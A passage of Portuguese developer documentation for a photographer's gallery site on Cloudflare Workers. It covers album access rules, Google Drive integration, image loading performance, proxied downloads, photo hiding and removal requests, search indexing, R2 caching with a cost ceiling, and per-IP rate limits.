**privados**, só com o passe `galeria`: um cookie assinado de 12 h, preso ao
caminho `/galeria/<slug>`, que o portão do Drive emite depois da declaração de
acesso. Sem o passe (nunca entrou, ou as 12 h acabaram), a galeria leva à página
do projeto, onde está o portão (`faltaSoOPasse()`, 6.19.5). Álbuns **"Em breve"** continuam fechados, com o mesmo 404 de rota
inexistente. O dono logado sempre vê. A decisão mora numa função só,
`podeVerGaleria()` em `src/galeria-acesso.js`.

A página pública de um álbum público leva primeiro à galeria (**"Ver e baixar
as fotos"**); o Drive virou opção secundária. A faixa do dono (atalhos do
painel, **"Atualizar lista"**) só aparece para o dono logado, e `?atualizar` só
relê o Drive para ele. Não há liberação gradual por porcentagem: isso foi
substituído pela abertura direta.

### Como ligar (uma vez)

1. [Google Cloud Console](https://console.cloud.google.com/) → um projeto →
   *APIs e serviços* → *Biblioteca* → **Google Drive API** → *Ativar*.
2. *Credenciais* → *Criar credenciais* → **Chave de API**. Em *Restrições de
   API*, restrinja à Drive API. Restrição de aplicativo: nenhuma — quem chama é
   o Worker, que não tem referenciador nem IP fixo.
3. `npx wrangler secret put GOOGLE_DRIVE_API_KEY` (ou painel da Cloudflare →
   Workers → fotos → *Settings* → *Variables and Secrets*).
4. A pasta do projeto tem de estar compartilhada como **"Qualquer pessoa com o
   link"** — uma chave de API só enxerga o que é público por link, que é o que
   o público já abre hoje.
5. No painel, o ícone de grade de cada projeto abre `/galeria/<slug>`.

Sem a chave, a página mostra esse passo a passo, e nada mais muda.

### O que a página faz

- **Grade justificada**: cada foto na proporção real, sem recorte; uma seção por
  subpasta (até 2 níveis), em ordem natural (`2.jpg` antes de `10.jpg`).
  Miniaturas do `lh3` na largura × DPR real do aparelho (densidade cheia,
  4.4.0), WebP decidido por decodificação de verdade, carga preguiçosa. O
  teto de 2× da 4.0.1 (`MINIATURA_DPR_TETO`) virou o **modo leve**, que só
  liga se o aparelho travar (ver *Densidade, modo leve e rede ruim* abaixo).
  O visualizador não tem teto.
- **Grade virtual (4.4.0)**: as linhas ficam em blocos de altura fixa e só os
  blocos perto da tela têm miniaturas (um `IntersectionObserver` por bloco).
  A abertura cria só os blocos das primeiras telas; o resto fica num calço
  com a mesma altura, completado no tempo ocioso. Na rolagem, os blocos **na**
  tela pedem primeiro; o que o dedo passou sem carregar vai para as
  "passadas", baixadas depois, com o dedo parado.
- **Visualizador** (PhotoSwipe 5, MIT, vendorizado em `vendor/photoswipe/` e
  servido em `/vendor/` — nenhum CDN de terceiro): abre na resolução da tela
  **em pixels físicos**, e o zoom pede a próxima largura da escada
  (`GALERIA_LARGURAS`) até o original. Gestos, teclado (setas, Esc) e
  `#foto=<id>` como link direto para uma foto. O **voltar** do celular fecha a
  camada de cima (a folha de download, depois a foto) em vez de sair da
  galeria — como num app. **Compartilhar** manda o link da foto (`?foto=`),
  não o arquivo. **Vídeo** (4.4.0) toca no próprio visualizador, num
  `<video>` servido por `/galeria/<slug>[/<capítulo>]/video/<id>` com `Range`.
  A rota tem as mesmas checagens do download e um limite por IP próprio
  (contador `galeria-video`, com os valores de `GALERIA_BAIXAR_BUCKET`), e o primeiro play copia o vídeo para o R2. Se ela
  falhar, o slide cai no player do Drive.
- **Downloads em duas versões, sem alterar a imagem** (o site não
  redimensiona nem recodifica, e só renomeia se o projeto ligar os nomes
  amigáveis; nos metadados, a data do JPEG vira a do download e a posição do
  GPS sai, 6.35.0): *tamanho
  máximo* — o original da pasta do projeto — e *para redes* — o arquivo **da
  pasta do Instagram** (`driveUrlInstagram`) que casa com a foto. A opção
  "para redes" só aparece nas fotos que têm esse par (a folha, o "Baixar tudo" e
  a seleção dizem quantas das fotos escolhidas têm). Android e computador:
  download comum de arquivo, em fila (uma foto a cada 0,7 s), sem folha de
  compartilhamento. **iPhone e iPad** (todo navegador do iOS é WebKit): o
  download comum cai no app Arquivos, longe do Fotos; por isso o botão
  principal é **"Salvar no Fotos"** (Web Share com o *arquivo* exato: a folha
  do iOS oferece *Salvar imagem*, que põe direto no Fotos, ou
  *Salvar N imagens*) e **"Baixar arquivo"** fica ao lado. Em lotes de até 10
  fotos / 80 MB (a folha do iOS segura tudo na memória da aba); se o sistema
  recusar os arquivos (`canShare`), cai sozinho no "Baixar arquivo". Ser iOS é a
  única checagem de plataforma da página (RETOMADA §5.13).
- **Sem escolha, sem folha** (4.8.0): uma foto só, sem versão de redes, sem
  Live Photo e fora do iPhone (`semEscolha()`) baixa direto por `baixaDireto()`:
  aviso "Download iniciado", sonda, `<a download>`. Se a sonda disser que o
  Google está segurando (429/503), abre a folha (`abreFolha(lista, true)`) e
  começa a fila por ela, com contagem e Cancelar. Erro vira aviso embaixo.
- **Favoritas** (o coração; lembradas no `localStorage` do aparelho): desde
  a 4.4.0, é a única marca, e a antiga "Seleção" (✓) foi juntada a elas. Com o
  filtro ligado, "Baixar" usa a mesma folha de download, uma foto por vez
  (nada de zip, que no celular não abre na galeria), e "Compartilhar" gera o
  link `#sel=` (ver *Compartilhar as favoritas*). A lista é uma por álbum,
  com as de todos os eventos: cada página conta e mostra só as dela, e nada é
  apagado por não estar na listagem. Teto de 5000; cheia, recusa a nova.
  Enquanto um link `#sel=` está aberto, o ano lembrado não filtra.
- **A tela avisa:** filtros que não se cruzam mostram "Nenhuma foto com estes
  filtros" e "Limpar filtros"; um `?foto=` de foto que saiu mostra um aviso; no
  celular, o corte do link em 300 favoritas também é avisado.

### Carga no celular

O que pesa na abertura e o que foi feito (30/10/2026), medido com o Lighthouse
mobile numa cópia local com a listagem da ecp125 (231 fotos): só a primeira
linha da grade tem `fetchpriority=high` e só a primeira tela é `eager`; a escada
das miniaturas ganhou degraus de 100 px até 800 (no celular, `w800` virava
`w700`); o WebP é decidido na hora por canvas (a decodificação assíncrona fica
só para quem não codifica WebP), então a grade sai no mesmo passo do script; o
CSS do visualizador entra com ele; o coração da miniatura é CSS; e no celular a
primeira foto é pré-carregada no `<head>` com o mesmo `srcset`. Antes/depois
(3 rodadas cada): desempenho 72–80 → 84–90, LCP 4,5–4,6 s → 3,1–3,7 s.

**Script como arquivo e primeira fileira no servidor (4.1.0, #252/#253).** O
script da galeria (~100 KB) saiu do HTML: é servido em `/galeria.<hash>.js`
(`GALERIA_JS` em `src/ui/galeria.js`; o hash FNV-1a do próprio texto, calculado
na carga do módulo) com `Cache-Control: immutable` de um ano, carregado com
`nonce` e `defer` — os dados continuam no `<script type="application/json"
id="g-dados">`, antes dele. E a primeira linha da primeira seção vem pronta no
`<main>` (`primeiraFileiraHTML`): a mesma conta da grade do script com os
números do celular (alvo 300 px, 3 px entre fotos), só quando a linha é a
mesma de 320 a 430 px de tela, não é a última da seção e não tem vídeo. Cada
miniatura cresce na proporção dela (`--r`), então fecha justa sem o servidor
saber a largura; o `sizes` pede a mesma densidade do script ao abrir (a
cheia, desde a 4.4.0), para os dois pedirem o mesmo arquivo. As fontes do `<picture>` levam
`media="(max-width: 430px)"` e a `<img>` é um GIF vazio: no desktop a fileira
fica escondida e nada baixa. O script tira a fileira (`#g-pre`) ao montar a
grade. `tests/galeria-script.test.js` e `tests/galeria-fileira.test.js`
fixam os dois; os roteiros `verifica:*` servem o arquivo do script.

**Faixa de chips no servidor (4.1.2).** A faixa `#g-chips` saía do servidor
vazia e com `hidden`; `montaChips()` a abria quando o script rodava. Em rede
lenta o script chega segundos depois da primeira pintura, e a faixa (55 px no
celular) empurrava a grade inteira: CLS de 0,75 a 0,81 nas páginas de evento
do álbum, que sempre têm mais de um fotógrafo. Agora `chipsProntosHTML`
(`src/ui/galeria.js`) escreve no HTML os chips que o servidor conhece, seções
(ou anos) e fotógrafos, com a mesma marcação que `montaChips()` produz sem
filtro ligado. O script continua montando a faixa dele por cima, na mesma
altura. A regra de quais chips existem mora, portanto, em dois lugares (o
script não importa módulos): quem segura as duas cópias juntas é o roteiro
`verifica:galeria`, bloco "Chips do servidor", que compara o HTML do servidor
com o que o script monta em três páginas (seções, fotógrafos, anos) e a
altura do cabeçalho antes e depois do script. Mudou um, mude o outro; o
roteiro reprova se divergirem. "Favoritas", "Só as novas" e a seleção
recebida por link dependem do aparelho e seguem só no script; numa galeria
simples em que só elas existem, a faixa ainda abre depois.
`tests/galeria-chips.test.js` fixa o que o servidor decide.
A segunda parte do pulo era o fim da página: sem grade, a navegação de
capítulos do fim (`.g-cap-fim`) e o rodapé ficavam na primeira tela e o script
os empurrava para fora dela (mais 0,11 de CLS). Com `GRADE_RESERVA_MIN` (40)
fotos ou mais, o `<main>` sai com `.g-reserva` (`min-height:100svh`), e o
script tira a classe logo depois de `diagramaTudo()`. Abaixo de 40 a grade
pode ser mais baixa que a tela e a reserva faria o rodapé subir; ali fica
como era.

**Teto de densidade (14/11/2026, 4.0.1).** Em produção, na ecp125, com Pixel 7
emulado (DPR 2,625, 4G lento, CPU 4×), o LCP da galeria era 5,3 s: a grade
pedia a miniatura de 1200 px (237 KB) para um quadradinho de ~390 px. Com o
teto em 2×, a mesma foto sai na de 800–1000 (119–172 KB). O `imagesizes` da
pré-carga leva o fator por `(min-resolution: Xdppx)` e o script usa a mesma
escada (`MINIATURA_DPR_DEGRAUS`, enviada em `D.dpr`): fator diferente nos dois
lados baixaria a foto do LCP duas vezes, e o `verifica:galeria` reprova isso
("1 pedido só" a 390@3 e 412@2,625).

**Densidade, modo leve e rede ruim (4.4.0).** A pedido do dono, a grade
voltou à densidade cheia. A pré-carga e a primeira fileira do servidor também
pedem a cheia, sem os degraus de `min-resolution`. O fator fica gravado em
cada foto quando ela pede o arquivo: mudar de modo vale para as próximas, e a
grade se refazendo não troca a que já veio. Os modos:

- **Modo leve** (`#g-main[data-leve]`, "cpu" ou "rede"). Volta ao teto de 2×
  (a escada de `D.dpr`) quando há três tarefas longas de 150 ms ou mais em
  10 s depois da abertura (só no Chrome/Android: o Safari não tem
  `longtask`), ou quando 4 das últimas 6 miniaturas da tela levaram mais de
  2,5 s.
- **Rede muito ruim** (`#g-main[data-rede]`, "conexao" ou "medida"). Entra
  quando o Chrome anuncia 2G (`navigator.connection.effectiveType`) ou
  quando 3 das últimas 6 miniaturas da tela levaram mais de 6 s. As próximas
  miniaturas pedem 1 pixel físico por pixel da tela. Com a tela pronta e o
  dedo parado, as da tela sobem para a densidade de antes, 2 por vez e antes
  das passadas. Um buraco na tela cancela as subidas em voo, que voltam para
  a baixa em cache. Subida acima de 8 s, ou que falha, pausa as subidas por
  30 s. Três subidas seguidas em menos de 1,5 s tiram a página do modo
  "medida"; o modo "conexao" sai quando o Chrome anuncia uma rede melhor. No
  visualizador, a foto abre com 1 pixel por pixel da tela e sobe para a
  resolução cheia depois de 700 ms parada nela, ou na hora, ao ampliar; a
  pré-carga é só da seguinte.

### Ocultar uma foto

Desde a v2.2.0, o dono, logado, abre a foto no visualizador da galeria e toca no
botão do olho (**"Ocultar dos visitantes"**). A foto some da galeria para o
público — o visitante recebe a lista já sem ela, nem o ID chega à página — e o
download dela vira 404 para o público. O dono continua vendo (miniatura apagada
com o selo **"Oculta"**) e pode baixar; tocar de novo mostra a foto aos
visitantes. A faixa do dono diz quantas estão ocultas.

A lista fica no próprio evento, no campo `fotosOcultas` (IDs de arquivo do
Drive), na chave KV `events`; teto de 500 por projeto (`GALERIA_MAX_OCULTAS` em
`src/config.js`). A rota é `POST /api/galeria/ocultar`, com JSON
`{ slug, foto, oculta: true|false }`: exige sessão do painel (401 sem), responde
400 para foto inválida ou `oculta` que não seja booleano, 404 para projeto
inexistente e 409 se passar do teto; devolve `{ ocultas: [...] }`. Custa 1
escrita de KV por clique (só o dono), e pode levar até ~2 min para sumir para
todos (cache de 30 s do isolate + 30 s do KV + propagação do KV). A foto
continua no Drive: ocultar tira da galeria do site; para tirar de vez, apaga-se
no Drive. É o caminho de um pedido de remoção (LGPD) — o texto do painel na
seção de pedidos agora diz para ocultar na galeria e depois remover no Drive. O
backup/restauração e o formulário do painel só gravam IDs válidos.

**Foto oculta também não é capa (6.13.1).** Se ela está nas "Fotos de capa" ou é
a capa escolhida de um evento, sai da home, da página do projeto, da espera do
lançamento, do destaque, da abertura do álbum, do `og:image`, do JSON-LD e do
relatório para o cliente. A próxima capa assume; sem nenhuma, o projeto aparece
como um sem capa. O registro não muda: mostrar a foto de novo devolve a capa. A
regra é uma só, `comCapasVisiveis()` em `src/drive.js`. A ocultação é por
projeto (pode ser só curadoria); a decisão de um pedido de remoção vale para as
cópias também (abaixo). Teste: `tests/oculta-na-capa.test.js`.

### Pedir remoção de uma foto (visitante)

Sob a legenda de cada foto no visualizador há o link **"Pedir remoção"**:
texto pequeno e apagado (contraste de 5,3:1 no pior caso, acima do mínimo AA),
alvo de toque de 44 px por padding, alcançável pelo Tab, sem ícone na barra e
só para visitantes (o dono não o vê). Abre um `<dialog>` nativo (fora do
trap de foco do PhotoSwipe) com a miniatura, **e-mail** (obrigatório),
**motivo** (sou eu / menor de idade / outro), mensagem opcional, campo-isca
`company_website` e token do formulário. O Turnstile só é carregado quando o
diálogo abre. A confirmação diz que o fotógrafo vai analisar e que a resposta
chega por e-mail; a foto continua na galeria até a decisão.

**Rota própria** (`POST /api/galeria/remocao`) em vez do
`/api/removal-request`: este exige telefone, consentimento e um método de
identificação da foto, e não oculta nada. O final comum (gravar o pedido e
mandar os e-mails) é compartilhado (`registraPedidoPublico`). A ordem é
token, teto de pedidos por IP, Turnstile, validação, acesso ao
álbum, foto na listagem e então registrar o pedido (nada é ocultado nesse
caminho); o pedido segue ao painel e por e-mail ao dono.

**O campo-isca não descarta pedido (6.36.1).** O preenchimento automático pode
escrever nele, e a resposta era "Pedido enviado" sem nada gravado. Na remoção (os
dois formulários) e no suporte ele só marca o pedido (`isca: true`, com uma linha no
e-mail ao dono); quem barra robô é o token, o limite por IP e o Turnstile.

**O token leva o projeto (6.36.1).** `escopoDaRemocao(slug)`, em
`src/galeria-acesso.js`. O passe de família/privado é um cookie preso a
`/galeria/<slug>`, e o navegador não o manda para `/api/galeria/remocao`: sem o
token da página, todo pedido desses álbuns era recusado. Teste que manda o cookie à
mão não pega isso.

**O pedido pelo formulário com o link da foto (6.23.0, #503)** vale o mesmo que
este: `fotoDoLink()` (`src/mesma-foto.js`) reconhece o `?foto=` da galeria (curto
ou inteiro), `/f/<id>/…`, o download e o link do Drive, acha a foto nas listas do
D1 e grava `origem: 'galeria'` e os campos da foto, no projeto em que ela está.
Link que não é de foto, código que serve a duas ou banco fora do ar: o pedido segue
só com o link, como antes. Teste: `tests/remocao-pelo-link.test.js`.

**Limites** (`src/config.js`): `GALERIA_REMOCAO_PEDIDOS_POR_IP_DIA` = 30 pedidos
por IP e dia; depois, até `GALERIA_REMOCAO_EMAIL_POR_IP_DIA` = 200 a mais (no
plano pago vão ao painel e por e-mail; no gratuito, só por e-mail); depois, 429
com uma frase clara. Pedido de menor ganha prioridade e
assunto próprio, sem furar limite nenhum.

**Dados e decisão.** O pedido **não esconde a foto**: ela continua na galeria
até o dono decidir no painel. **Remover da galeria** coloca a foto em
`fotosOcultas` (some do HTML, do sitemap, do JSON-LD e do download para o
público, em até ~2 min), resolve o pedido e avisa quem pediu e o autor;
**Manter na galeria** resolve o pedido, deixa (ou devolve) a foto visível e
avisa quem pediu e o autor. `PUT /api/removal-requests/<id>/resolve` aceita
`{desfecho: 'removida' | 'mantida_na_galeria'}`; os nomes antigos `mantida` e
`devolvida` ainda valem. Se o projeto do pedido não for achado, a resposta é
409, o pedido fica aberto e ninguém é avisado. **Manter** nunca reexpõe uma foto
que outro pedido já mandou remover (409; o cartão diz que ela já foi removida).
O campo `ocultasPendentes` não é mais gravado (um
backup antigo com ele ainda restaura).

**A mesma foto em outro projeto (6.20.0, #496).** Um evento pode estar publicado
no fotos e no álbum da turma, cada um com a sua pasta no Drive: o arquivo é o
mesmo, o identificador não. **Remover da galeria** oculta a foto e as cópias, em
todos os projetos, numa gravação só; a resposta traz `tambem` (de onde mais ela
saiu), `semVaga` (projeto no teto de fotos ocultas) ou `semConferirCopias` (o D1
não respondeu: vale só no projeto do pedido). Cópia é o mesmo nome, a mesma medida
e o mesmo tamanho em bytes (`src/mesma-foto.js`, sobre as listas de
`galeria_snapshot`); só o nome não serve, porque a câmera o repete, e uma versão
reexportada não é achada. `GET /api/removal-requests` devolve `noAr` nos pedidos
removidos cuja foto ainda aparece em algum lugar, inclusive os decididos antes
disto, e o painel os mostra como pendentes. `POST /api/removal-requests/<id>/foto`
`{ocultar}` resolve: `true` oculta; `false` registra que ela fica (a pessoa voltou
atrás). Nenhum dos dois manda e-mail.

**O arquivo no Drive (6.22.0, #501).** O site só lê o Drive: remover tira a foto do
ar, e quem tem o link da pasta continua vendo o arquivo. Ele fica lá por decisão do
dono (28/12/2026): nada no site pede para apagar (6.36.2). A lista devolve
`noDrive: [{ id, onde }]`, os arquivos dela que estão em alguma pasta (a do pedido
primeiro); o cartão mostra o link de cada um até a lista da pasta ser relida sem ele. O pedido guarda `fotoMedidas`: quem apaga a foto do
Drive antes de decidir ainda tira as cópias do ar. No Live Photo, o vídeo é outro
arquivo e entra na lista; apagada só a foto, ele viraria item da galeria, e a
releitura o oculta (`src/voltaram.js`).

**No Google (6.30.0, #525).** `resolve` e `/foto` devolvem também `noGoogle`: o começo
do endereço da foto e o das cópias (`https://<domínio>/f/<id>/`, que pega todos os
tamanhos), só de galeria indexável (`galeriaIndexavel`). O painel os mostra com o passo
a passo do Search Console (docs/RELEASE.md, "Tirar uma foto do Google com urgência").

**As pastas ao lado (6.29.0, #522, `src/ao-lado.js`).** A página do evento oferece
"Para o Instagram" e "Só os vídeos", e a versão da foto que está ali é outro arquivo.
Ela é achada pela regra do "para redes" (`casaRedes`, pelo nome) e a cópia do vídeo,
por nome e bytes, em todo projeto em que a foto está; o que já foi para a lixeira sai
(`consultaArquivo`). Como lê o Drive, `resolve` e `/foto` não
a trazem, e a lista só avisa que há pasta ao lado (`pastasAoLado`): o painel
desenha os cartões e pede `?pastas=1` em seguida. Testes: `tests/ao-lado.test.js`.

**Ocultar pela galeria** segue valendo só
naquele projeto, e o dono é avisado de onde mais a foto está (`aindaEm`). A editora,
que cuida só do álbum dela, não é: o que ficar oculto num projeto e no ar em outro
aparece ao dono no fim de Pedidos (6.25.0, #507, `src/rota-ocultas.js`), que oculta
também lá ou deixa assim. Mostrar de novo pelo olho uma foto que saiu a pedido, ou
uma cópia dela, é recusado (409, `saiuAPedido`, 6.26.0, #513) até o dono registrar que
a pessoa voltou atrás (`/foto` com `ocultar: false`).

**O arquivo que volta (6.27.0, #518, `src/voltaram.js`).** Uma cópia nova do
arquivo removido entra na pasta com outro identificador, e quem tem o link da pasta
pode pô-la lá. O envio recusa (403 `removido`) o que tem o mesmo nome e os
mesmos bytes; a releitura da pasta oculta o que ENTROU nela e bate do mesmo jeito,
antes de guardar a lista, e o dono recebe o link por e-mail. Sem largura e altura na
conta: quem envia não as manda, e o Drive demora a dizê-las de um arquivo
recém-chegado. O que já estava na pasta quando o pedido foi decidido não é mexido
(é o "Ainda no ar"), nem o que está numa pasta lida pela primeira vez. O cron das
12:00 UTC completa as medidas dos pedidos de antes da 6.22.0 (`completaMedidas`).
Testes: `tests/galeria-sumiram.test.js`, `tests/envio.test.js`, `verifica:envio`.

Testes da remoção: `tests/mesma-foto.test.js` e, no D1 de verdade, `tests/workers/mesma-foto.workers.test.js`.

Custo: ver `TODO.md`. Testes:
`tests/galeria-remocao.test.js`; `verifica:galeria` e `verifica:painel`
("Pedidos da galeria").

### No Google

Desde 29/10/2026 (decisão do dono), a galeria de álbum **público e listado**
é indexável: sem `noindex` (meta `index,follow,max-image-preview:large`, sem
`X-Robots-Tag`), título "Fotos de <evento> — <data> · Luca F. Chala", descrição
própria, `canonical`, cartão de link com a capa (`/f/<id>/og`) e JSON-LD
`ImageGallery` com o `author` no mesmo `Person` (`@id`) do resto do site. O
alt de cada foto é "<evento> — foto i de n". **Continuam com `noindex`:**
família, privado (com o perfil do painel: `no-store`), não listado
(`visible: false`), a prévia de PR, a visão do dono e a página de erro/pasta
vazia; "Em breve" é 404. A regra é `galeriaIndexavel()` em `src/sitemap.js`
(sitemap e página usam a mesma).

**Cache.** Visitante de álbum público recebe `Cache-Control: private,
no-cache`: `private` porque a página leva o nonce da CSP (um cache
compartilhado o repetiria); `no-cache` para foto oculta sair na próxima
visita; sem `no-store`, o voltar do navegador usa o bfcache. A economia de cota
é a listagem de 10 min, não o HTML. Família/privado e dono seguem `no-store`.

**Sitemaps.** O `/sitemap.xml` lista a URL de cada galeria indexável com
`lastmod`, sem chamar o Drive. As fotos (`image:image`, até 1000 por URL) ficam
num sitemap por galeria, `/sitemap-galeria-<slug>.xml`, anunciado pelo índice
`/sitemap-galerias.xml` (linha `Sitemap:` no `robots.txt`). Um por galeria por
causa do plano gratuito (o da época): uma listagem fria custava até 30 subrequests
(hoje `GALERIA_MAX_CHAMADAS` = 26; no pago, os `*_PAGO`) e o teto é 50 — duas no mesmo pedido estourariam.
Ficam na raiz porque um sitemap só vale para URLs do próprio diretório para
baixo.

**O endereço da foto é o do site (6.18.2).** O sitemap de imagens e o JSON-LD
dão ao Google `/f/<id>/1600?k=…`, no domínio de quem publica a galeria, e não o
do `lh3.googleusercontent.com`. São duas regras do Google: imagem em outro
domínio só vale no sitemap se esse domínio também for verificado no Search
Console, e a ferramenta de remoção só aceita endereço verificado. O lh3 é do
Google, então nenhuma das duas valia. De quebra, a foto ocultada passa a dar 404
no endereço que o Google conhece. O `/f/` precisa ficar aberto no `robots.txt`:
fechá-lo tira todas as fotos da busca de imagens.

**A foto grande não abre dentro do Google.** A rota responde `CORP: same-site`,
então o Google Imagens mostra a miniatura dele e leva à galeria para ver a foto
inteira, onde estão o crédito e o botão de remoção. É de propósito: não afrouxe.

**Os eventos do álbum da turma** não anunciam sitemap de imagens (só a página de
cada um, no `/sitemap-galeria-<slug>.xml`): são fotos de menores. As páginas são
públicas e o Google pode ler as fotos delas mesmo assim; anunciar mil de uma vez
é outra coisa, e a decisão é do dono.

**Downloads fora.** `Disallow: /galeria/*/baixar/` nos grupos `*` e de busca do
`robots.txt`, `X-Robots-Tag: noindex` em toda resposta do proxy e
`rel="nofollow"` nos links de download e do Drive: robô baixando original
gastaria a cota do Drive e do Worker. O `Content-Signal` (`search=yes, ai-train=yes,
ai-input=yes` desde a v3.11.0, decisão do dono) fica em todos os grupos, e
todo grupo repete o `Disallow` do download e o do `/dashboard` (um robô com
grupo próprio ignora o `*`); a `/api/` fica aberta porque a galeria busca
`/api/galeria` no navegador e o Google precisa dela para renderizar — o Lighthouse o acusa como diretiva desconhecida (é a
única falha do SEO, 92), e o Google ignora a linha.

**Foto oculta ou pedido de remoção:** sai do HTML e do sitemap de imagens no
próximo pedido (o mesmo prazo de qualquer mudança do painel, até ~2 min), e o
`lastmod` muda, para o Google reler. O endereço da foto (`/f/<id>/…`) passa a dar
404. Para tirar **do Google** com urgência: Search Console → **Remoções** →
*Nova solicitação* → *Remover todos os URLs com este prefixo*, com
`https://<domínio>/f/<id>/` (passo a passo em [`RELEASE.md`](./RELEASE.md)).

### Compartilhar as favoritas

Com o filtro **Favoritas** ligado, o botão **"Compartilhar"** do topo
gera `/galeria/<slug>#sel=<id>.<id>…` (até 300 fotos; no celular, pela folha
do sistema; no computador, copia o link). Quem abre vê só essas fotos, com o
chip **"Seleção recebida"** (toque para ver todas) e **"Guardar nas minhas
favoritas"**. O fragmento não vai ao servidor: nada é gravado nem contado. Em
álbum de família ou privado o link continua pedindo o passe do portão (#213).

### Por que o download passa pelo Worker

`/galeria/<slug>/baixar/<id>?v=redes|max`: o original só sai com a chave, que
nunca vai ao navegador; e o nome do arquivo (**exatamente** o do Drive, sem
prefixo, via `Content-Disposition` e `X-Nome-Arquivo`) só o servidor controla. O
proxy **não é aberto**: o id tem de estar na listagem da pasta daquele projeto
(e, em `redes`, o arquivo servido sai da listagem da pasta do Instagram *desse*
projeto, nunca do pedido), senão 404 sem buscar nada. Os bytes passam sem
conversão (`Cache-Control: private, no-transform`).

**Como a foto casa com o arquivo do Instagram.** Pelo nome sem extensão,
ignorando maiúscula/minúscula e a normalização Unicode (`001.HEIC` casa com
`001.jpg`). Se não há nome igual, vale o do Instagram sem uma marca
(`insta`, `ig`, `instagram`, `redes`, `lowres`, separada por `-`, `_`, ponto ou
espaço, no fim ou no meio do nome): `b.jpg` casa com `b-insta.jpg` e, desde a
3.7.2, `Zenite-07.jpg` casa com `Zenite_lowres-07.jpg`. Por último, vale o
arquivo com UMA palavra qualquer a mais (só letras; número nunca), com `-`, `_`,
`+`, ponto e espaço valendo o mesmo: `Banda_Clovis-23.jpg` casa com
`Banda_Clovis-downsided-23.jpg`. Nome
igual sempre ganha de sufixo; com nomes repetidos em subpastas, vale o da mesma
subpasta e, na falta, o primeiro em ordem natural. Sem par: sem "para redes".

### Pré-cópia para o R2 (4.9.0)

A conta do Drive é pessoal, e o Google trava o download de um arquivo quando
muita gente o baixa ao mesmo tempo (`downloadQuotaExceeded`, #233). Desde a
3.8.3 o original vai para o R2 (`o/<id>`) no primeiro download e os seguintes
saem de lá; o furo era o primeiro, que no lançamento é de todo mundo junto.

Não há mais pré-cópia de álbum (`src/precopia.js` e `R2_PRECOPIA_SLUGS`
saíram; o dono decidiu, 17/12/2026). O original vai para o R2 só quando alguém
o baixa: o primeiro download grava em segundo plano (`copiaOriginalParaR2`) e
fica **30 dias** a partir da gravação (`R2_ORIGINAL_VALIDADE_MS`), sem renovar.
Vencido não é servido (`originalVencido`). Expiração de verdade: o lifecycle
do bucket, que o dono roda uma vez:

```
npx wrangler r2 bucket lifecycle add fotos-album originais-30d o/ --expire-days 30
```

- Ocultar ou remover uma foto continua apagando a cópia (`apagaCopiasDaFoto`).
- Medição do teto (`usoAtualizado`) segue no cron diário/5 min de `src/index.js`;
  sem ela o teto falha fechado e nada grava.
- `/api/healthz` não traz mais o bloco `precopia`.

**Teto de custo (`src/r2-limite.js`).** A Cloudflare não para o R2 sozinha
(só manda aviso de cobrança), então o teto mora no código: nenhuma gravação no
bucket passa de `R2_LIMITE_GB` (wrangler.toml, hoje 200 desde 02/12/2026; aceita 1 a 1000).
Vale para a cópia do original no primeiro download e para as
miniaturas.
- O cron soma o tamanho de todos os objetos do bucket a cada hora e grava em
  `r2:uso` no KV; entre medições, quem grava soma o que gravou. Quem grava lê
  esse número (memória do isolate por 1 min).
- **Falha fechada:** sem medição (ou com o KV fora), nada grava.
- Teto cheio: o site continua igual, e o que não está no R2 sai do Google.
- Em 90%, o self-test do healthz avisa (o alerta de sempre). O campo `r2` do
  healthz traz `usoGb`, `limiteGb`, `objetos`, `medidoEm` e `cheio`.
- Custo máximo de armazenamento: (teto − 10 GB grátis) × US$ 0,015 por mês;
  com 100 GB, US$ 1,35. As gravações (classe A) ficam presas ao número de
  arquivos; as leituras (classe B) ao limite de downloads por IP.

### Custo

A listagem fica 10 min (`GALERIA_LISTA_TTL_S`) na memória do isolate e na Cache
API do data center — **nenhuma escrita em KV**. Uma pasta enorme sai parcial,
com aviso na página, em vez de estourar o teto de 50 subrequests do plano
gratuito (`GALERIA_MAX_FOTOS`, `GALERIA_MAX_PASTAS`, `GALERIA_MAX_CHAMADAS`; no
plano pago valem os `*_PAGO`).
*Atualizar lista* relê na hora.

**Duas listagens frias na mesma requisição.** A página (e o download "para
redes") lê a pasta do projeto *e* a do Instagram. Pior caso de subrequests:
26 (`GALERIA_MAX_CHAMADAS`) + 6 (`GALERIA_MAX_CHAMADAS_IG`, a pasta do Instagram
tem só um arquivo por foto, mas com teto próprio) + ~4 de Cache API + ~4 de KV,
sessão e contador ≈ 47 no pior caso, abaixo das 50 do plano gratuito (o teto do Instagram foi
a parte que encolheu). Pasta do Instagram grande demais para o teto: as fotos
além dele ficam sem "para redes", nunca com a versão errada. Se a pasta do
Instagram não puder ser lida, a página abre normalmente, sem "para redes", e só
o dono vê o motivo. Com as duas em cache, nada disso chama o Drive.

**Downloads contados.** Cada download da galeria feito por visitante (não pelo
dono) soma em `baixar_redes:<slug>` e `baixar_max:<slug>` no Durable Object,
mais o balde do dia (nunca KV por visitante), e aparece na coluna
**"Galeria ↓"** do *Total desde o início* e no CSV (`baixarRedes`,
`baixarMax`). São ~2 linhas escritas por foto baixada (total + dia): 750 pessoas
× 20 downloads ≈ 30 mil linhas, dentro das 100 mil/dia do plano gratuito, mas é
o número a olhar num evento grande. Cada download continua sendo 1 requisição
de Worker + 1 subrequest. Leituras que não são download (compartilhar, a
segunda leitura do "Salvar no Fotos" no iPhone) pedem o mesmo arquivo com
`&c=0` e não contam.

**Limite por IP no download.** O visitante gasta uma ficha de um balde por IP
(`GALERIA_BAIXAR_BUCKET`: 6 mil de rajada, 20 mil por hora — um Wi-Fi de evento
com 750 pessoas e ~20 fotos por hora cabe), no mesmo `RateLimiter` do portão:
+1 chamada ao Durable Object (≈ 3 linhas escritas por download com a contagem)
e, esgotado, 429 com `Retry-After` antes de qualquer leitura do Drive. O dono
(logado) é isento. A galeria, nas leituras que ela mesma faz (compartilhar,
"Salvar no Fotos"), mostra a espera e não repete sozinha; um link `<a download>`
não consegue ler o 429 (o navegador mostra o erro dele).

**Visitas e aberturas ignoram robôs conhecidos** (`verifiedBot` do Cloudflare e
`ROBO_UA_RE` em `src/config.js`: Googlebot, Bingbot, prévias de link...), e os
robôs do próprio site: o indexador da busca pelo rosto (pelo token
`X-Rosto-Indexador` ou pelo nome, `fotos-rosto-indexador`), o das versões leves
dos vídeos (`fotos-video-leve`) e o vigia do status (`lucafchala-status`). A
lista é conservadora de propósito: os números do painel podem incluir robôs
desconhecidos. **"Uma abertura por navegador por hora"** vale pelo cookie
`gv_<slug>` (e `gv_<slug>_<capítulo>`), preso ao caminho da galeria **no
